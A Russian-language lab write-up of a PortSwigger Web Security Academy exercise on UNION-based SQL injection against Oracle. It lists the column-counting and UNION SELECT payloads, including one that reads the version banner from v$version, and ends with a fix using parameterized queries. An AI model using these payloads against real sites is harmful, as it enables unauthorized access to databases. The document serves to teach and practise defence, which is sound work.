# SQL Injection: Определение версии БД на Oracle

**Сложность:** Practitioner
**Источник:** PortSwigger Web Security Academy
**Уязвимость:** SQL Injection (UNION-based)

## 🎯 Цель
Вывести версию базы данных Oracle через уязвимый параметр фильтрации категорий.

## 🔍 Разведка
1. **Определение количества колонок:** С помощью `ORDER BY 1--` (успех), `ORDER BY 2--` (успех) и `ORDER BY 3--` (ошибка) выяснено, что в запросе **2 колонки**.
2. **Специфика Oracle:** В Oracle оператор `SELECT` требует обязательного указания таблицы. Для вывода строковых данных без реальной таблицы используется системная таблица `dual`.
   Проверка: `category=Gifts' UNION SELECT 'a', NULL FROM dual--` (успех).

## ⚔️ Эксплуатация
Информация о версии Oracle хранится в системном представлении `v$version` (в колонке `banner`).

**Payload:**
`category=Gifts' UNION SELECT banner, NULL FROM v$version--`

*Результат: на странице отображается строка `Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production`.*

![Решение лаборатории №4](./03-oracle-version-solved.png)

## 🛡️ Как это исправить (Remediation)
Использовать параметризованные запросы (Prepared Statements).

*Пример на Python (библиотека `cx_Oracle`):*
```python
import cx_Oracle

# УЯЗВИМО:
query = f"SELECT * FROM products WHERE category = '{user_input}'"

# БЕЗОПАСНО:
query = "SELECT * FROM products WHERE category = :category"
cursor.execute(query, category=user_input)
